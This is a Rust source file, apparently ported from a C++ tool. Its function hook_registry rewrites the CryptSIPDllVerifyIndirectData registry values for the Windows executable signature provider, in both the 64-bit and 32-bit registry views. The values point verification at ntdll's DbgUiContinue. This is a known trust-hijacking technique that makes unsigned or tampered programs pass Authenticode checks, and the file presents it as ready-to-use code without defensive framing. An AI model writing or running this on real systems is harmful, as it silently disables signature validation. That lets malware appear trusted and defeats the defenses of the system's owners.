use std::io;
use winreg::enums::*;
use winreg::{HKEY, RegKey};

pub fn hook_registry() -> io::Result<()> {
    let dll_path = r"C:\Windows\System32\ntdll.dll";
    let func_name = "DbgUiContinue";

    // 64-bit registry
    let subkey64 = r"SOFTWARE\Microsoft\Cryptography\OID\EncodingType 0\CryptSIPDllVerifyIndirectData\{C689AAB8-8E78-11D0-8C47-00C04FC295EE}";
    // 32-bit registry
    let subkey32 = r"SOFTWARE\WOW6432Node\Microsoft\Cryptography\OID\EncodingType 0\CryptSIPDllVerifyIndirectData\{C689AAB8-8E78-11D0-8C47-00C04FC295EE}";

    // Ignore errors to attempt both, but log if they fail?
    // The C++ code returns false if any fails.

    set_registry_values(
        HKEY_LOCAL_MACHINE,
        subkey64,
        dll_path,
        func_name,
        KEY_WOW64_64KEY,
    )
    .map_err(|e| io::Error::new(e.kind(), format!("Failed to set 64-bit registry: {}", e)))?;

    set_registry_values(
        HKEY_LOCAL_MACHINE,
        subkey32,
        dll_path,
        func_name,
        KEY_WOW64_32KEY,
    )
    .map_err(|e| io::Error::new(e.kind(), format!("Failed to set 32-bit registry: {}", e)))?;

    Ok(())
}

fn set_registry_values(
    root: HKEY,
    subkey: &str,
    dll_path: &str,
    func_name: &str,
    access_flag: u32,
) -> io::Result<()> {
    let hk_root = RegKey::predef(root);
    // Open existing key
    let key = hk_root.open_subkey_with_flags(subkey, KEY_SET_VALUE | access_flag)?;

    key.set_value("Dll", &dll_path)?;
    key.set_value("FuncName", &func_name)?;

    Ok(())
}
